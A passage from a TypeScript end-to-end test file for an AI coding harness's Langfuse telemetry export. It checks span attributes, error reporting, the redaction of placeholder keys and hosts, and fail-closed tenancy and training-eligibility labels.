  on('session.start', (_$, e) => ({ cwd: e.cwd }))
  on('turn.start', (_$, e) => ({ turnId: e.turnId }))
  on('turn.complete', (_$, e) => ({ text: e.answer, usage: e.usage }))
  on('http.fetch', (_$, e) => {
    fetches.push({
      url: e.url,
      method: e.init?.method ?? 'GET',
      headers: e.init?.headers ?? {},
      body: typeof e.init?.body === 'string' ? e.init.body : undefined,
    })
    if (e.url.endsWith('/api/public/otel/v1/traces')) {
      return { value: { status: options.langfuseStatus ?? 200, ok: (options.langfuseStatus ?? 200) < 400, headers: {}, text: '{}' } }
    }
    if (e.url.endsWith('/api/public/health')) {
      return { value: { status: 200, ok: true, headers: {}, text: '{"status":"OK","version":"4.92.0"}' } }
    }
    if (e.url.includes('/api/public/traces?')) {
      const status = options.langfuseStatus ?? 200
      return {
        value: {
          status,
          ok: status < 400,
          headers: {},
          text: JSON.stringify({ data: options.sessionTraces ?? [], meta: { totalItems: (options.sessionTraces ?? []).length } }),
        },
      }
    }
    if (e.url.includes('/api/public/traces/')) {
      return { value: { status: 200, ok: true, headers: {}, text: JSON.stringify({ observations: [{ id: '1' }, { id: '2' }, { id: '3' }] }) } }
    }
    return { value: { status: 404, ok: false, headers: {}, text: '' } }
  })
  on('tool.call', () => ({ result: 'ok' } as never))
  return { fetches, clock }
}

test('E2E telemetry: orthanc_cli reads, errors, subagent prompts, and host redaction export cleanly', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on)
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })

  // Before any turn, /trace still verifies Langfuse health and session connectivity.
  const preTrace = await $.command.run({ command: 'trace', args: '' } as never)
  expect(preTrace.text).toContain('Tracing on: lf.example.com')
  expect(preTrace.text).toContain('Langfuse health: OK v4.92.0.')
  expect(preTrace.text).toContain('Session traces in Langfuse (sess-e2e-1): 0 total.')

  // Main turn: one read-only success + one orthanc_cli error envelope.
  await $.turn.start({ text: 'inspect ontology and dataset', turnId: 'turn-main-1' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'dataset get', args: ['ri.foundry.main.dataset.00000000-0000-0000-0000-000000000000'] } as never)
  await $.turn.complete({
    reason: 'answer',
    answer: 'dataset get failed',
    usage: { input_tokens: 10, output_tokens: 20, model: 'claude-sonnet-4-6' },
  } as never)

  // Subagent turn: turn.start with agentId must preserve prompt input.
  await $.turn.start({ text: 'subagent check ontology', turnId: 'turn-sub-1', agentId: 'sub-agent-9' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [], agentId: 'sub-agent-9' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'subagent done', agentId: 'sub-agent-9' } as never)

  // Let fire-and-forget exportTurn fetches settle.
  await clock.settle()

  const otlpPosts = fetches.filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
  expect(otlpPosts).toHaveLength(2)

  // Never leak keys or active profile host in exported payloads.
  for (const post of otlpPosts) {
    expect(post.body).not.toContain('pk-lf-test')
    expect(post.body).not.toContain('sk-lf-test')
    expect(post.body).not.toContain('acme.custom-stack.example.net')
    expect(post.body).not.toContain('jane@example.com')
  }

  const mainBody = JSON.parse(otlpPosts[0]!.body!)
  const mainSpans = mainBody.resourceSpans[0].scopeSpans[0].spans as Array<{ name: string; status: { code: number; message?: string }; attributes: Array<{ key: string; value: Record<string, unknown> }> }>
  const attrMap = (span: (typeof mainSpans)[number]) =>
    Object.fromEntries(span.attributes.map(a => [a.key, a.value.stringValue ?? a.value.intValue ?? a.value.boolValue ?? (a.value.arrayValue as { values?: Array<{ stringValue?: string }> })?.values?.map(v => v.stringValue)]))

  const root = mainSpans.find(s => s.name === 'claude-foundry turn')!
  expect(attrMap(root)['foundry.orthanc.call_count']).toBe(2)
  expect(attrMap(root)['foundry.error_count']).toBe(1)
  expect(attrMap(root)['foundry.has_error']).toBe(true)
  expect(attrMap(root)['langfuse.trace.tags']).toContain('error')

  const readSpan = mainSpans.find(s => s.name === 'orthanc_cli ontology list')!
  expect(attrMap(readSpan)['orthanc.command']).toBe('ontology list')
  expect(attrMap(readSpan)['orthanc.operation']).toBe('ontology.list')
  expect(attrMap(readSpan)['orthanc.mode']).toBe('read')
  expect(readSpan.status.code).toBe(1)

  const errSpan = mainSpans.find(s => s.name === 'orthanc_cli dataset get')!
  expect(errSpan.status.code).toBe(2)
  expect(attrMap(errSpan)['langfuse.observation.level']).toBe('ERROR')
  expect(attrMap(errSpan)['foundry.error_type']).toBe('api-error')
  expect(attrMap(errSpan)['orthanc.operation']).toBe('dataset.get')

  const subBody = JSON.parse(otlpPosts[1]!.body!)
  const subRoot = subBody.resourceSpans[0].scopeSpans[0].spans.find((s: { name: string }) => s.name === 'claude-foundry subagent turn')
  const subAttrs = Object.fromEntries(subRoot.attributes.map((a: { key: string; value: Record<string, unknown> }) => [a.key, a.value.stringValue]))
  expect(subAttrs['foundry.agent.id']).toBe('sub-agent-9')
  expect(subAttrs['foundry.turn.id']).toBe('turn-sub-1')
  expect(subAttrs['langfuse.observation.input']).toContain('subagent check ontology')

  const postTrace = await $.command.run({ command: 'trace', args: '' } as never)
  expect(postTrace.text).toContain('Session telemetry: 2 exported, 0 export failed · 3 Orthanc calls (1 failed)')
  expect(postTrace.text).toContain('Langfuse has last trace: 3 observations.')
})

test('E2E /trace surfaces auth diagnostics on 401 without leaking keys', async ($, on) => {
  const { clock } = setupTelemetryHarness(on, { langfuseStatus: 401 })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'test auth failure', turnId: 'turn-auth-1' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done' } as never)
  await clock.settle()

  const diag = await $.command.run({ command: 'trace', args: '' } as never)
  expect(diag.text).toContain('HTTP 401')
  expect(diag.text).toContain('Langfuse auth failed on export')
  expect(diag.text).toContain('Langfuse session query auth failed (HTTP 401)')
  expect(diag.text).not.toContain('pk-lf-test')
  expect(diag.text).not.toContain('sk-lf-test')
})

// ---------- E2E: tenant & training-eligibility stamping (failure 17) ----------

type OtlpSpan = { name: string; attributes: Array<{ key: string; value: Record<string, unknown> }> }
const LANGFUSE_ENV = { HOME: '/home/tester', LANGFUSE_BASE_URL: 'https://lf.example.com', LANGFUSE_PUBLIC_KEY: 'pk-lf-test-1234', LANGFUSE_SECRET_KEY: 'sk-lf-test-5678' }

async function exportOneTurn($: Parameters<Parameters<typeof test>[1]>[0], on: On, options: HarnessOptions) {
  const { fetches, clock } = setupTelemetryHarness(on, options)
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'list ontologies', turnId: 'turn-tenancy' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', usage: { input_tokens: 1, output_tokens: 1, model: 'claude-sonnet-4-6' } } as never)
  await clock.settle()
  const posts = fetches.filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
  expect(posts).toHaveLength(1)
  const spans = JSON.parse(posts[0]!.body!).resourceSpans[0].scopeSpans[0].spans as OtlpSpan[]
  const attrs = (span: OtlpSpan) => Object.fromEntries(span.attributes.map(a => [a.key, a.value.stringValue ?? a.value.boolValue ?? a.value.intValue]))
  const root = spans.find(span => span.name === 'claude-foundry turn')!
  return { root: attrs(root), children: spans.filter(span => span !== root).map(attrs), body: posts[0]!.body! }
}

test('E2E tenancy: no FOUNDRY_TRACE_* set stamps the root fail-closed as client-prod', async ($, on) => {
  const { root, children } = await exportOneTurn($, on, {})
  expect(root['langfuse.environment']).toBe('client-prod')
  expect(root['foundry.tenant_class']).toBe('client')
  expect(root['foundry.training_eligible']).toBe(false)
  expect(root['foundry.profile']).toBe('acme')
  expect(root['foundry.approval_mode']).toBe('yolo')
  expect(typeof root['foundry.harness_version']).toBe('string')
  expect(String(root['foundry.harness_version'])).not.toBe('')
  expect(children.length).toBeGreaterThan(0)
  for (const child of children) expect(child['langfuse.environment']).toBe('client-prod')
})

test('E2E tenancy: a profile on the sandbox allowlist is zap-sandbox and training-eligible', async ($, on) => {
  const { root, children } = await exportOneTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_SANDBOX_PROFILES: 'other,acme' } })
  expect(root['langfuse.environment']).toBe('zap-sandbox')
  expect(root['foundry.tenant_class']).toBe('internal-sandbox')
  expect(root['foundry.training_eligible']).toBe(true)
  expect(root['foundry.profile']).toBe('acme')
  for (const child of children) expect(child['langfuse.environment']).toBe('zap-sandbox')
})

test('E2E tenancy: an unlisted profile stays client even with FOUNDRY_TRACE_ENV=zap-sandbox', async ($, on) => {
  const { root } = await exportOneTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'zap-sandbox', FOUNDRY_TRACE_SANDBOX_PROFILES: 'other' } })
  expect(root['langfuse.environment']).toBe('client-prod')
  expect(root['foundry.training_eligible']).toBe(false)
})

test('E2E tenancy: FOUNDRY_TRACE_ENV=eval marks the run eval and training-eligible', async ($, on) => {
  const { root } = await exportOneTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'eval' } })
  expect(root['langfuse.environment']).toBe('eval')
  expect(root['foundry.tenant_class']).toBe('eval')
  expect(root['foundry.training_eligible']).toBe(true)
})

test('E2E tenancy: FOUNDRY_TRACE_ENV=client-prod beats the allowlist', async ($, on) => {
  const { root } = await exportOneTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'client-prod', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' } })
  expect(root['langfuse.environment']).toBe('client-prod')
  expect(root['foundry.tenant_class']).toBe('client')
  expect(root['foundry.training_eligible']).toBe(false)
})

test('E2E tenancy: otel.env supplies the tenancy keys when the environment has none', async ($, on) => {
  const otelEnvFile = [
    'OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=https://lf.example.com/api/public/otel/v1/traces',
    'FOUNDRY_TRACE_SANDBOX_PROFILES="acme"',
  ].join('\n')
  const { root } = await exportOneTurn($, on, { env: { HOME: '/home/tester' }, otelEnvFile })
  expect(root['langfuse.environment']).toBe('zap-sandbox')
  expect(root['foundry.training_eligible']).toBe(true)
})

test('E2E tenancy: otel.env cannot relabel a run the environment declared client-prod', async ($, on) => {
  const otelEnvFile = [
    'OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=https://lf.example.com/api/public/otel/v1/traces',
    'FOUNDRY_TRACE_ENV=eval',
    'FOUNDRY_TRACE_SANDBOX_PROFILES=acme',
  ].join('\n')
  const { root } = await exportOneTurn($, on, { env: { HOME: '/home/tester', FOUNDRY_TRACE_ENV: 'client-prod' }, otelEnvFile })
  expect(root['langfuse.environment']).toBe('client-prod')
  expect(root['foundry.training_eligible']).toBe(false)
})
